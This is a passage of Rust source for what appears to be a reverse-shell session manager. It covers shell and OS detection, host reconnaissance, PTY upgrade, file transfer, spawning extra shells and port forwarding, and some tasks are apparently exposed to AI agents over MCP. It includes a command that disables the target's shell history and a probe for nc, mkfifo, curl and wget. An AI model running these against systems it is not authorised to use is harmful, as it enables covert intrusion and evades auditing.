//! Session lifecycle, probing, PTY upgrade, command execution and tasks.

use std::collections::{HashMap, VecDeque};
use std::io::Write;
use std::net::Shutdown;
use std::path::{Path, PathBuf};
use std::time::{Duration, Instant};

use mio::net::TcpStream;
use mio::Token;

use crate::config::Options;
use crate::core::App;
use crate::log::SessionLog;
use crate::mcp::McpPending;
use crate::pty::agent;
use crate::pty::messenger::{self, Frame, Messenger};
use crate::util::{self, decode_lossy};

/// Maximum bytes buffered for a single shell command capture (32 MiB).
pub const MAX_CAPTURE: usize = 32 * 1024 * 1024;
/// Maximum bytes queued on a session socket before treating it as stuck (32 MiB).
pub const MAX_OUTBUF: usize = 32 * 1024 * 1024;
/// Bytes of recent shell output retained for replay on attach.
pub const LAST_LINES_BYTES: usize = 16 * 1024;

/// Target operating system.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Os {
    /// Unix-like target.
    Unix,
    /// Windows target.
    Windows,
}

impl Os {
    /// Human readable name used in logs and module logic.
    pub fn as_str(&self) -> &'static str {
        match self {
            Os::Unix => "Unix",
            Os::Windows => "Windows",
        }
    }
}

/// Session interaction type.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SessionType {
    /// Raw byte relay.
    Raw,
    /// Line based interaction with local line editing.
    Readline,
    /// PTY via the Python agent (or detected directly).
    Pty,
}

impl SessionType {
    /// Display label.
    pub fn as_str(&self) -> &'static str {
        match self {
            SessionType::Raw => "Raw",
            SessionType::Readline => "Readline",
            SessionType::Pty => "PTY",
        }
    }
}

/// Windows shell subtype.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ShellSubtype {
    /// cmd.exe.
    Cmd,
    /// PowerShell.
    Psh,
}

/// Reasons a session process is booting.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BootStep {
    /// Suppress target history.
    Histfile,
    /// Discover binaries.
    Binaries,
    /// Gather hostname/system/arch.
    SystemInfo,
    /// Record shell pid.
    ShellPid,
    /// Record user name.
    User,
    /// Record tty.
    Tty,
    /// Record working directory.
    Cwd,
    /// Probe remote python version.
    PythonVersion,
    /// First persistent shell check.
    Persistent1,
    /// Second persistent shell check.
    Persistent2,
    /// Finished.
    Done,
}

/// What a pending shell operation is for.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PendingKindTag {
    Determine,
    DeployAgent,
    Boot(BootStep),
    Task,
}

/// How a pending shell op completes.
enum PendingKind {
    Raw { expect: Expect },
    Marker { start: String, end: String },
}

enum Expect {
    Determine {
        name1: String,
        val1: String,
        name2: String,
        val2: String,
    },
    DeployAgent,
}

/// A shell command waiting for a response.
pub struct PendingShell {
    tag: PendingKindTag,
    kind: PendingKind,
    buffer: Vec<u8>,
    deadline: Instant,
    max_capture: usize,
    truncated: bool,
}

/// Purpose of an agent EXEC job.
#[derive(Debug, Clone)]
pub enum AgentPurpose {
    /// Print output live to stdout.
    Print,
    /// Collect output for the current task.
    Collect,
    /// Stream upload data to stdin.
    Upload,
}

/// An in-flight agent stream job.
pub struct AgentJob {
    purpose: AgentPurpose,
    stdout_id: [u8; 2],
    stderr_id: [u8; 2],
    out: Vec<u8>,
    err: Vec<u8>,
    out_closed: bool,
    err_closed: bool,
    deadline: Option<Instant>,
    max_capture: usize,
    truncated: bool,
}

/// One prepared upload item.
#[derive(Debug, Clone)]
pub struct UploadFile {
    /// Name on the target.
    pub filename: String,
    /// Raw bytes to upload.
    pub data: Vec<u8>,
    /// True when the bytes are a gzip tar archive to extract remotely.
    pub is_archive: bool,
}

/// Task queued on a session.
pub enum Task {
    /// Execute a command and print its output.
    ExecPrint(String),
    /// Execute a command and collect output (MCP exec).
    ExecCollect { cmd: String, mcp: McpPending },
    /// Prepare and upload local files / URLs.
    Upload {
        items: Vec<String>,
        remote_dir: Option<String>,
        mcp: Option<McpPending>,
    },
    /// Upload already-prepared items.
    UploadPrepared {
        files: Vec<UploadFile>,
        remote_dir: Option<String>,
        mcp: Option<McpPending>,
    },
    /// Download remote items into a local folder.
    Download {
        items: Vec<String>,
        dest: Option<String>,
        open_after: bool,
        mcp: Option<McpPending>,
    },
    /// Run a script (already fetched, bytes) on the target.
    Script { content: Vec<u8> },
    /// Spawn an additional reverse shell.
    Spawn {
        port: Option<u16>,
        host: Option<String>,
    },
    /// Force an upgrade of the current shell.
    Upgrade,
    /// Open a local port forward.
    PortFwd {
        lhost: String,
        lport: u16,
        rhost: String,
        rport: u16,
    },
    /// Change the remote working directory.
    ChangeCwd { path: String },
}

enum UploadStage {
    Finalize {
        temp_path: String,
        dest_path: String,
        is_archive: bool,
        remote_dir: String,
    },
}

enum TaskRun {
    ExecPrint,
    ExecCollect {
        mcp: McpPending,
    },
    Upload {
        files: Vec<UploadFile>,
        remote_dir: String,
        index: usize,
        stage: UploadStage,
        mcp: Option<McpPending>,
        uploaded: Vec<String>,
    },
    Download {
        items: Vec<String>,
        dest: PathBuf,
        open_after: bool,
        mcp: Option<McpPending>,
    },
    Script,
    Spawn,
    ChangeCwd {
        path: String,
    },
}

/// A remote shell session.
pub struct Session {
    /// Numeric session id.
    pub id: u32,
    /// Event loop token.
    pub token: Token,
    /// Non-blocking socket.
    pub socket: TcpStream,
    /// Peer IP.
    pub peer_ip: String,
    /// Peer port.
    pub peer_port: u16,
    /// Local address the peer connected to.
    pub local_host: String,
    /// Local port the peer connected to.
    pub local_port: u16,
    /// Listener id for reverse sessions.
    pub listener_id: Option<u32>,
    /// "reverse" or "bind".
    pub source: &'static str,
    /// Target OS once detected.
    pub os: Option<Os>,
    /// Shell interaction type.
    pub session_type: SessionType,
    /// Windows shell subtype.
    pub subtype: Option<ShellSubtype>,
    /// Whether the shell is interactive.
    pub interactive: bool,
    /// Whether the shell echoes input.
    pub echoing: bool,
    /// Whether a PTY is ready.
    pub pty_ready: bool,
    /// Detected prompt bytes.
    pub prompt: Vec<u8>,
    /// Host name.
    pub hostname: String,
    /// OS name (Linux/Darwin/...).
    pub system: String,
    /// Architecture.
    pub arch: String,
    /// Target user.
    pub user: String,
    /// Shell process id.
    pub shell_pid: Option<String>,
    /// Target tty.
    pub tty: Option<String>,
    /// Cached target working directory.
    pub cwd_cache: Option<String>,
    /// Display name.
    pub name: String,
    /// Per-session local directory.
    pub directory: PathBuf,
    /// Session log.
    pub log: SessionLog,
    /// Recent output bytes for replay.
    pub last_lines: VecDeque<u8>,
    /// Bytes received from socket.
    pub bytes_received: u64,
    /// Bytes sent to socket.
    pub bytes_sent: u64,
    /// Pending writes.
    pub outbuf: VecDeque<u8>,
    /// Whether WRITABLE interest is currently registered.
    pub write_interest: bool,
    /// TLV decoder.
    pub messenger: Messenger,
    /// True once the Python agent is deployed.
    pub agent: bool,
    /// Active pending shell op.
    pending: Option<PendingShell>,
    /// Active agent job.
    agent_job: Option<AgentJob>,
    /// Stream id counter for agent exec.
    stream_next: u16,
    /// Queued tasks.
    pub tasks: VecDeque<Task>,
    /// Currently running task.
    current_task: Option<TaskRun>,
    /// Boot steps remaining.
    boot_steps: VecDeque<BootStep>,
    /// Boot data.
    bins: HashMap<String, Option<String>>,
    has_persistent_shell: Option<bool>,
    persistent_pid: Option<String>,
    python_version: Option<(u32, u32, u32)>,
    python_bin: Option<String>,
    /// True when a freshly connected session has not been upgraded yet.
    pub is_new: bool,
    /// Upgrade attempted flag.
    pub upgrade_attempted: bool,
    /// Uploaded remote paths (for cleanup module).
    pub uploaded_paths: Vec<String>,
    /// Closed flag.
    pub closed: bool,
    /// Estimated rtt in milliseconds.
    pub rtt_ms: Option<f64>,
    /// Whether this session is waiting for initial boot to finish.
    pub booting: bool,
    /// True while a worker is preparing upload files for this session.
    pub preparing_upload: bool,
    /// Whether first-attach module hooks already ran.
    pub first_attach_done: bool,
}

impl Session {
    /// Create a session around an accepted socket.
    #[allow(clippy::too_many_arguments)]
    pub fn new(
        id: u32,
        token: Token,
        socket: TcpStream,
        peer_ip: String,
        peer_port: u16,
        local_host: String,
        local_port: u16,
        listener_id: Option<u32>,
        source: &'static str,
        options: &Options,
    ) -> Self {
        let directory = options
            .basedir
            .join("sessions")
            .join(format!("pending-{id}"));
        Session {
            id,
            token,
            socket,
            peer_ip,
            peer_port,
            local_host,
            local_port,
            listener_id,
            source,
            os: None,
            session_type: SessionType::Raw,
            subtype: None,
            interactive: false,
            echoing: false,
            pty_ready: false,
            prompt: Vec::new(),
            hostname: String::new(),
            system: String::new(),
            arch: String::new(),
            user: String::new(),
            shell_pid: None,
            tty: None,
            cwd_cache: None,
            name: String::new(),
            directory,
            log: SessionLog::buffered(options),
            last_lines: VecDeque::new(),
            bytes_received: 0,
            bytes_sent: 0,
            outbuf: VecDeque::new(),
            write_interest: false,
            messenger: Messenger::new(),
            agent: false,
            pending: None,
            agent_job: None,
            stream_next: 1,
            tasks: VecDeque::new(),
            current_task: None,
            boot_steps: VecDeque::new(),
            bins: HashMap::new(),
            has_persistent_shell: None,
            persistent_pid: None,
            python_version: None,
            python_bin: None,
            is_new: true,
            upgrade_attempted: false,
            uploaded_paths: Vec::new(),
            closed: false,
            rtt_ms: None,
            booting: true,
            preparing_upload: false,
            first_attach_done: false,
        }
    }

    /// Whether the session is ready for user interaction.
    pub fn ready(&self) -> bool {
        !self.booting && !self.closed
    }

    /// Display label for tables.
    pub fn type_label(&self) -> &'static str {
        self.session_type.as_str()
    }

    /// Start the OS/shell determination probe.
    pub fn begin(&mut self, app: &mut App) {
        let name1 = util::rand_alpha(4).unwrap_or_else(|_| "aaaa".to_string());
        let val1 = util::rand_alpha(4).unwrap_or_else(|_| "bbbb".to_string());
        let name2 = util::rand_alpha(4).unwrap_or_else(|_| "cccc".to_string());
        let val2 = util::rand_alpha(4).unwrap_or_else(|_| "dddd".to_string());
        let cmd = format!(" {name1}={val1} {name2}={val2}; echo ${name1}${name2}\n");
        self.send_bytes(&cmd.into_bytes());
        let now = Instant::now();
        self.pending = Some(PendingShell {
            tag: PendingKindTag::Determine,
            kind: PendingKind::Raw {
                expect: Expect::Determine {
                    name1,
                    val1,
                    name2,
                    val2,
                },
            },
            buffer: Vec::new(),
            deadline: now + Duration::from_secs(app.options.timeout_short.max(1)),
            max_capture: 65_536,
            truncated: false,
        });
    }

    /// Enqueue a task for this session.
    pub fn push_task(&mut self, task: Task) {
        self.tasks.push_back(task);
    }

    /// Queue an exec-print task.
    pub fn push_exec_print(&mut self, cmd: &str) {
        self.tasks.push_back(Task::ExecPrint(cmd.to_string()));
    }

    /// Queue an upload of local items/URLs.
    pub fn push_upload(&mut self, items: Vec<String>, remote_dir: Option<String>) {
        self.tasks.push_back(Task::Upload {
            items,
            remote_dir,
            mcp: None,
        });
    }

    /// Queue a download.
    pub fn push_download(&mut self, items: Vec<String>, dest: Option<String>, open_after: bool) {
        self.tasks.push_back(Task::Download {
            items,
            dest,
            open_after,
            mcp: None,
        });
    }

    /// Queue script execution.
    pub fn push_script(&mut self, content: Vec<u8>) {
        self.tasks.push_back(Task::Script { content });
    }

    /// Queue spawning a new shell.
    pub fn push_spawn(&mut self, port: Option<u16>, host: Option<String>) {
        self.tasks.push_back(Task::Spawn { port, host });
    }

    // ---------------------------------------------------------------------
    // Socket I/O
    // ---------------------------------------------------------------------

    /// Queue bytes for sending, writing directly when possible.
    pub fn send_bytes(&mut self, data: &[u8]) {
        if data.is_empty() || self.closed {
            return;
        }
        if self.outbuf.is_empty() {
            match self.socket.write(data) {
                Ok(n) if n == data.len() => {
                    self.bytes_sent += n as u64;
                    return;
                }
                Ok(n) => {
                    self.bytes_sent += n as u64;
                    self.outbuf.extend(&data[n..]);
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    self.outbuf.extend(data);
                }
                Err(_) => {
                    self.closed = true;
                    return;
                }
            }
        } else {
            self.outbuf.extend(data);
        }
        if self.outbuf.len() > MAX_OUTBUF {
            self.closed = true;
        }
    }

    /// Flush pending writes; returns true when the buffer is empty.
    pub fn flush_outbuf(&mut self) -> bool {
        while !self.outbuf.is_empty() {
            let (front, _) = self.outbuf.as_slices();
            match self.socket.write(front) {
                Ok(0) => {
                    self.closed = true;
                    return false;
                }
                Ok(n) => {
                    self.outbuf.drain(..n);
                    self.bytes_sent += n as u64;
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => return false,
                Err(_) => {
                    self.closed = true;
                    return false;
                }
            }
        }
        true
    }

    /// Called by the event loop when the socket is readable.
    pub fn on_readable(&mut self, app: &mut App) {
        let mut buf = vec![0u8; app.options.network_buffer_size.max(1024)];
        loop {
            match std::io::Read::read(&mut self.socket, &mut buf) {
                Ok(0) => {
                    self.closed = true;
                    break;
                }
                Ok(n) => {
                    self.bytes_received += n as u64;
                    let data = buf[..n].to_vec();
                    self.process_incoming(app, &data);
                    if self.closed {
                        break;
                    }
                }
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => break,
                Err(_) => {
                    self.closed = true;
                    break;
                }
            }
        }
    }

    fn process_incoming(&mut self, app: &mut App, data: &[u8]) {
        if self.agent {
            match self.messenger.feed(data) {
                Ok(frames) => {
                    for frame in frames {
                        self.handle_frame(app, frame);
                        if self.closed {
                            break;
                        }
                    }
                }
                Err(e) => {
                    app.logger.error(&format!("Session {}: {}", self.id, e));
                    self.closed = true;
                }
            }
            return;
        }
        if self.pending.is_some() {
            if let Some(pending) = self.pending.as_mut() {
                if pending.buffer.len() + data.len() > pending.max_capture {
                    pending.truncated = true;
                    let take = pending.max_capture.saturating_sub(pending.buffer.len());
                    pending
                        .buffer
                        .extend_from_slice(&data[..take.min(data.len())]);
                } else {
                    pending.buffer.extend_from_slice(data);
                }
            }
            self.check_pending(app);
            return;
        }
        self.route_shell_output(app, data);
    }

    fn handle_frame(&mut self, app: &mut App, frame: Frame) {
        match frame.kind {
            messenger::SHELL => {
                if frame.data.is_empty() {
                    self.closed = true;
                    return;
                }
                if self.pending.is_some() {
                    // Pre-agent trap detection during deployment.
                    if let Some(pending) = self.pending.as_mut() {
                        if pending.buffer.len() + frame.data.len() <= pending.max_capture {
                            pending.buffer.extend_from_slice(&frame.data);
                        }
                    }
                    return;
                }
                self.route_shell_output(app, &frame.data);
            }
            messenger::RESIZE => {}
            messenger::STREAM => {
                if frame.data.len() < messenger::STREAM_BYTES {
                    return;
                }
                let mut id = [0u8; 2];
                id.copy_from_slice(&frame.data[..2]);
                let payload = &frame.data[2..];
                let mut completed = false;
                if let Some(job) = self.agent_job.as_mut() {
                    if id == job.stdout_id || id == job.stderr_id {
                        let is_stdout = id == job.stdout_id;
                        if payload.is_empty() {
                            if is_stdout {
                                job.out_closed = true;
                            } else {
                                job.err_closed = true;
                            }
                        } else {
                            match job.purpose {
                                AgentPurpose::Print => {
                                    let mut out = std::io::stdout();
                                    let _ = out.write_all(payload);
                                    let _ = out.flush();
                                }
                                _ => {
                                    if job.out.len() + job.err.len() + payload.len()
                                        > job.max_capture
                                    {
                                        job.truncated = true;
                                    } else if is_stdout {
                                        job.out.extend_from_slice(payload);
                                    } else {
                                        job.err.extend_from_slice(payload);
                                    }
                                }
                            }
                        }
                        completed = job.out_closed && job.err_closed;
                    }
                }
                if completed {
                    self.finish_agent_job(app, None);
                }
            }
            _ => {}
        }
    }

    fn route_shell_output(&mut self, app: &mut App, data: &[u8]) {
        for &b in data {
            if self.last_lines.len() >= LAST_LINES_BYTES {
                self.last_lines.pop_front();
            }
            self.last_lines.push_back(b);
        }
        self.log.record(data, false);
        if app.attached == Some(self.id) {
            app.write_attached_raw(data);
        }
    }

    fn check_pending(&mut self, app: &mut App) {
        let Some(pending) = self.pending.as_ref() else {
            return;
        };
        match &pending.kind {
            PendingKind::Raw { expect } => match expect {
                Expect::Determine { .. } => {
                    if self.determine_ready(&pending.buffer) {
                        self.finish_determine(app);
                    }
                }
                Expect::DeployAgent => {
                    if self.try_finish_deploy(app) {
                        // handled inside
                    }
                }
            },
            PendingKind::Marker { start, end } => {
                if let Some(result) = extract_between(&pending.buffer, start, end) {
                    let text = decode_lossy(&result).trim().to_string();
                    self.complete_pending(app, PendingOutcome::Text(text));
                }
            }
        }
    }

    fn complete_pending(&mut self, app: &mut App, outcome: PendingOutcome) {
        let Some(pending) = self.pending.take() else {
            return;
        };
        if pending.truncated {
            app.logger
                .warn(&format!("Session {}: command output truncated", self.id));
        }
        match pending.tag {
            PendingKindTag::Determine => {}
            PendingKindTag::DeployAgent => {}
            PendingKindTag::Boot(step) => self.handle_boot_result(app, step, outcome),
            PendingKindTag::Task => self.handle_task_result(app, outcome),
        }
    }

    // ---------------------------------------------------------------------
    // Determination and boot
    // ---------------------------------------------------------------------

    fn determine_ready(&self, buffer: &[u8]) -> bool {
        let Some(pending) = self.pending.as_ref() else {
            return false;
        };
        let PendingKind::Raw {
            expect:
                Expect::Determine {
                    name1,
                    val1,
                    name2: _,
                    val2,
                },
        } = &pending.kind
        else {
            return false;
        };
        let data = decode_lossy(buffer);
        if data.contains(&format!("{val1}{val2}")) {
            return true;
        }
        if data.contains(&format!(
            "'{name1}' is not recognized as an internal or external command"
        )) {
            return data.contains("batch file.\r\n");
        }
        if let Ok(re) = regex::Regex::new(r"PS[^\r\n]*>") {
            if re.is_match(&data) {
                return true;
            }
        }
        if data.contains(&format!(
            "The term '{name1}={val1}' is not recognized as the name of a cmdlet"
        )) {
            if let Ok(re) = regex::Regex::new(r"or operable[^\r\n]*>") {
                return re.is_match(&data);
            }
        }
        if let Ok(re) = regex::Regex::new(r"Microsoft Windows[^\r\n]*>") {
            if re.is_match(&data) {
                return true;
            }
        }
        if let Ok(re) = regex::Regex::new(r"[A-Za-z]:\\[^\r\n]*>\s*$") {
            if re.is_match(&data) {
                // Exclude PowerShell prompts.
                let last_line = data.lines().last().unwrap_or("");
                if !last_line.trim_start().starts_with("PS ") {
                    return true;
                }
            }
        }
        false
    }

    fn finish_determine(&mut self, app: &mut App) {
        let Some(pending) = self.pending.take() else {
            return;
        };
        let (name1, val1, name2, val2) = match &pending.kind {
            PendingKind::Raw {
                expect:
                    Expect::Determine {
                        name1,
                        val1,
                        name2,
                        val2,
                    },
            } => (name1.clone(), val1.clone(), name2.clone(), val2.clone()),
            _ => return,
        };
        let response = decode_lossy(&pending.buffer);
        let marker = format!("{val1}{val2}");
        if response.contains(&marker) {
            self.os = Some(Os::Unix);
            self.echoing = response.contains(&format!("echo ${name1}${name2}"));
            let echoed_cmd = format!(" {name1}={val1} {name2}={val2}; echo ${name1}${name2}");
            let head = if self.echoing && response.contains(&echoed_cmd) {
                response
                    .split_once(&echoed_cmd)
                    .map(|(h, _)| h)
                    .unwrap_or("")
            } else {
                response.split_once(&marker).map(|(h, _)| h).unwrap_or("")
            };
            self.interactive = !head.trim().is_empty();
            self.prompt = if self.interactive {
                head.lines().last().unwrap_or("").as_bytes().to_vec()
            } else {
                Vec::new()
            };
            if !app.options.keep_history {
                self.boot_steps.push_back(BootStep::Histfile);
            }
            self.boot_steps.push_back(BootStep::Binaries);
            self.boot_steps.push_back(BootStep::SystemInfo);
            self.boot_steps.push_back(BootStep::ShellPid);
            self.boot_steps.push_back(BootStep::User);
            self.boot_steps.push_back(BootStep::Tty);
            self.boot_steps.push_back(BootStep::Cwd);
            self.boot_steps.push_back(BootStep::Persistent1);
            self.boot_steps.push_back(BootStep::Persistent2);
        } else if response.contains(&format!(
            "The term '{name1}={val1}' is not recognized as the name of a cmdlet"
        )) || regex::Regex::new(r"PS[^\r\n]*>")
            .map(|re| re.is_match(&response))
            .unwrap_or(false)
        {
            self.os = Some(Os::Windows);
            self.session_type = SessionType::Raw;
            self.subtype = Some(ShellSubtype::Psh);
            self.interactive = true;
            self.echoing = false;
            self.prompt = response.lines().last().unwrap_or("").as_bytes().to_vec();
            self.boot_steps.push_back(BootStep::SystemInfo);
            self.boot_steps.push_back(BootStep::User);
            self.boot_steps.push_back(BootStep::Cwd);
        } else if response.contains(&format!(
            "'{name1}' is not recognized as an internal or external command"
        )) || regex::Regex::new("Microsoft Windows[^\r\n]*>")
            .map(|re| re.is_match(&response))
            .unwrap_or(false)
        {
            self.os = Some(Os::Windows);
            self.session_type = SessionType::Raw;
            self.subtype = Some(ShellSubtype::Cmd);
            self.interactive = true;
            self.echoing = true;
            self.prompt = response.lines().last().unwrap_or("").as_bytes().to_vec();
            self.boot_steps.push_back(BootStep::SystemInfo);
            self.boot_steps.push_back(BootStep::User);
            self.boot_steps.push_back(BootStep::Cwd);
        } else {
            self.closed = true;
            return;
        }
        if self.os == Some(Os::Windows) && response.contains('\x1b') {
            self.session_type = SessionType::Pty;
            self.echoing = true;
            self.pty_ready = true;
        }
        self.system = self.os.map(|o| o.as_str().to_string()).unwrap_or_default();
        self.hostname = self.peer_ip.clone();
        self.name = format!(
            "{}-{}-{}",
            self.hostname,
            self.peer_ip,
            self.system.to_uppercase()
        );
        if let Some(os) = self.os {
            if self.session_type == SessionType::Pty {
                self.pty_ready = true;
            }
            app.logger.debug(&format!(
                "Session {}: OS {} type {} interactive={} echoing={}",
                self.id,
                os.as_str(),
                self.session_type.as_str(),
                self.interactive,
                self.echoing
            ));
        }
        self.next_boot_step(app);
    }

    fn next_boot_step(&mut self, app: &mut App) {
        if self.closed {
            return;
        }
        let Some(step) = self.boot_steps.pop_front() else {
            self.after_boot(app);
            return;
        };
        let os = self.os.unwrap_or(Os::Unix);
        match &step {
            BootStep::Histfile => {
                self.start_marker_exec(
                    app,
                    "export HISTFILE=/dev/null HISTCONTROL=ignorespace 2>/dev/null",
                    PendingKindTag::Boot(step),
                    app.options.timeout_short,
                    MAX_CAPTURE,
                );
            }
            BootStep::Binaries => {
                if os == Os::Unix {
                    let binaries = "sh bash python python3 uname tty echo base64 wget curl tar rm stty find nc gzip chmod tr sed stat awk tail cut df id du cat mkfifo grep mktemp";
                    let cmd = format!("for i in {binaries}; do which $i 2>/dev/null || echo;done");
                    self.start_marker_exec(
                        app,
                        &cmd,
                        PendingKindTag::Boot(step),
                        app.options.timeout_long,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::SystemInfo => {
                let cmd = match os {
                    Os::Unix => {
                        let uname = self.bin("uname").unwrap_or_else(|| "uname".to_string());
                        format!(
                            "printf \"$({0} -n)\\t$({0} -s)\\t$({0} -m 2>/dev/null|grep -v unknown||{0} -p 2>/dev/null)\"",
                            uname
                        )
                    }
                    Os::Windows => "systeminfo".to_string(),
                };
                self.start_marker_or_agent_collect(app, step, &cmd);
            }
            BootStep::ShellPid => {
                if os == Os::Unix {
                    self.start_marker_exec(
                        app,
                        "echo $$",
                        PendingKindTag::Boot(step),
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::User => {
                let cmd = match os {
                    Os::Unix => "echo \"$(id -un)($(id -u))\"".to_string(),
                    Os::Windows => "whoami".to_string(),
                };
                self.start_marker_exec(
                    app,
                    &cmd,
                    PendingKindTag::Boot(step),
                    app.options.timeout_short,
                    MAX_CAPTURE,
                );
            }
            BootStep::Tty => {
                if os == Os::Unix {
                    self.start_marker_exec(
                        app,
                        "tty",
                        PendingKindTag::Boot(step),
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::Cwd => {
                let cmd = match os {
                    Os::Unix => {
                        let pid = self.shell_pid.clone().unwrap_or_else(|| "$$".to_string());
                        format!(
                            "readlink /proc/{pid}/cwd 2>/dev/null || lsof -p {pid} 2>/dev/null | awk '$4==\"cwd\" {{print $9;exit}}' | grep . || pwdx {pid} 2>/dev/null | awk '{{print $2;exit}}' | grep ."
                        )
                    }
                    Os::Windows => "cd".to_string(),
                };
                self.start_marker_exec(
                    app,
                    &cmd,
                    PendingKindTag::Boot(step),
                    app.options.timeout_short,
                    MAX_CAPTURE,
                );
            }
            BootStep::PythonVersion => {
                let py = self.python_bin.clone().unwrap_or_default();
                let q = util::shell_quote(&py);
                let cmd = format!("{q} -V 2>&1 || {q} --version 2>&1");
                self.start_marker_exec(
                    app,
                    &cmd,
                    PendingKindTag::Boot(step),
                    app.options.timeout_short,
                    MAX_CAPTURE,
                );
            }
            BootStep::Persistent1 => {
                if os == Os::Unix {
                    self.start_marker_exec(
                        app,
                        "echo $$",
                        PendingKindTag::Boot(step),
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::Persistent2 => {
                if os == Os::Unix {
                    self.start_marker_exec(
                        app,
                        "echo $$",
                        PendingKindTag::Boot(step),
                        app.options.timeout_short,
                        MAX_CAPTURE,
                    );
                    return;
                }
                self.handle_boot_result(app, step, PendingOutcome::Text(String::new()));
            }
            BootStep::Done => {
                self.after_boot(app);
            }
        }
    }

    fn start_marker_or_agent_collect(&mut self, app: &mut App, step: BootStep, cmd: &str) {
        if self.agent {
            self.start_agent_job(app, cmd, b'P', AgentPurpose::Collect, None);
        } else {
            self.start_marker_exec(
                app,
                cmd,
                PendingKindTag::Boot(step),
                app.options.timeout_long,
                MAX_CAPTURE,
            );
        }
    }

    fn handle_boot_result(&mut self, app: &mut App, step: BootStep, outcome: PendingOutcome) {
        let text = match outcome {
            PendingOutcome::Text(t) => t,
            PendingOutcome::Failed => String::new(),
        };
        match step {
            BootStep::Histfile => {}
            BootStep::Binaries => {
                let binaries = "sh bash python python3 uname tty echo base64 wget curl tar rm stty find nc gzip chmod tr sed stat awk tail cut df id du cat mkfifo grep mktemp";
                let lines: Vec<&str> = text.lines().collect();
                for (idx, name) in binaries.split_whitespace().enumerate() {
                    let path = lines
                        .get(idx)
                        .map(|s| s.trim().to_string())
                        .filter(|s| !s.is_empty() && s.starts_with('/'));
                    self.bins.insert(name.to_string(), path);
                }
                for missing in &app.options.no_bins {
                    self.bins.insert(missing.clone(), None);
                }
            }
            BootStep::SystemInfo => {
                if self.os == Some(Os::Unix) {
                    let parts: Vec<&str> = text.split('\t').collect();
                    if parts.len() >= 3 {
                        self.hostname = util::sanitize_meta(parts[0]);
                        self.system = util::sanitize_meta(parts[1]);
                        self.arch = util::sanitize_meta(parts[2]);
                    }
                } else {
                    self.parse_windows_systeminfo(&text);
                }
                self.rebuild_name();
            }
            BootStep::ShellPid => {
                if self.os == Some(Os::Unix)
                    && text.chars().all(|c| c.is_ascii_digit())
                    && !text.is_empty()
                {
                    self.shell_pid = Some(text);
                }
            }
            BootStep::User => {
                self.user = util::sanitize_meta(text.trim());
            }
            BootStep::Tty => {
                if text.starts_with('/') {
                    self.tty = Some(text);
                    self.session_type = SessionType::Pty;
                    self.pty_ready = true;
                }
            }
            BootStep::Cwd => {
                if !text.is_empty() {
                    self.cwd_cache = Some(text);
                }
            }
            BootStep::PythonVersion => {
                if let Some(caps) = regex::Regex::new(r"Python (\d+)\.(\d+)(?:\.(\d+))?")
                    .ok()
                    .and_then(|re| re.captures(&text))
                {
                    let major: u32 = caps
                        .get(1)
                        .and_then(|m| m.as_str().parse().ok())
                        .unwrap_or(0);
                    let minor: u32 = caps
                        .get(2)
                        .and_then(|m| m.as_str().parse().ok())
                        .unwrap_or(0);
                    let micro: u32 = caps
                        .get(3)
                        .and_then(|m| m.as_str().parse().ok())
                        .unwrap_or(0);
                    self.python_version = Some((major, minor, micro));
                }
            }
            BootStep::Persistent1 => {
                if !text.is_empty() && text.chars().all(|c| c.is_ascii_digit()) {
                    self.persistent_pid = Some(text);
                }
            }
            BootStep::Persistent2 => {
                if let Some(pid1) = self.persistent_pid.as_ref() {
                    if !text.is_empty() && text.chars().all(|c| c.is_ascii_digit()) {
                        self.has_persistent_shell = Some(*pid1 == text);
                        if *pid1 != text {
                            app.logger.warn(
                                "Non-persistent shell (fresh process per command); the Python agent cannot attach in-band",
                            );
                        }
                    }
                }
            }
            BootStep::Done => {}
        }
        self.next_boot_step(app);
    }

    fn parse_windows_systeminfo(&mut self, text: &str) {
        let cleaned: String = regex::Regex::new(r"\x1b\[[0-?]*[ -/]*[@-~]")
            .ok()
            .map(|re| re.replace_all(text, "").into_owned())
            .unwrap_or_else(|| text.to_string());
        let extract = |pattern: &str| -> String {
            regex::Regex::new(pattern)
                .ok()
                .and_then(|re| re.captures(&cleaned))
                .and_then(|c| c.get(1))
                .map(|m| m.as_str().trim().replace(' ', "_"))
                .unwrap_or_default()
        };
        self.hostname = util::sanitize_meta(&extract(r"(?m)^Host Name:\s+(.+)"));
        self.system = util::sanitize_meta(&extract(r"(?m)^OS Name:\s+(.+)"));
        self.arch = util::sanitize_meta(&extract(r"(?m)^System Type:\s+(.+)"));
    }

    fn rebuild_name(&mut self) {
        let host = if self.hostname.is_empty() {
            self.peer_ip.clone()
        } else {
            self.hostname.clone()
        };
        let system = if self.system.is_empty() {
            self.os
                .map(|o| o.as_str().to_uppercase())
                .unwrap_or_default()
        } else {
            self.system.to_uppercase()
        };
        let arch = if self.arch.is_empty() {
            String::new()
        } else {
            format!("-{}", self.arch)
        };
        self.name = format!("{}~{}-{}{}", host, self.peer_ip, system, arch);
        let safe = self.name.replace(['/', '\\'], "_");
        self.directory = self.log_directory_placeholder(&safe);
    }

    fn log_directory_placeholder(&self, safe: &str) -> PathBuf {
        // Rebuilt relative to the configured base directory in after_boot.
        PathBuf::from(safe)
    }

    fn after_boot(&mut self, app: &mut App) {
        if self.booting && !self.boot_steps.is_empty() {
            return;
        }
        // Unix upgrade path: probe the python interpreter, then deploy the agent.
        if self.os == Some(Os::Unix)
            && !app.options.no_upgrade
            && self.session_type != SessionType::Pty
            && !self.agent
            && self.python_version.is_none()
            && !self.upgrade_attempted
        {
            self.upgrade_attempted = true;
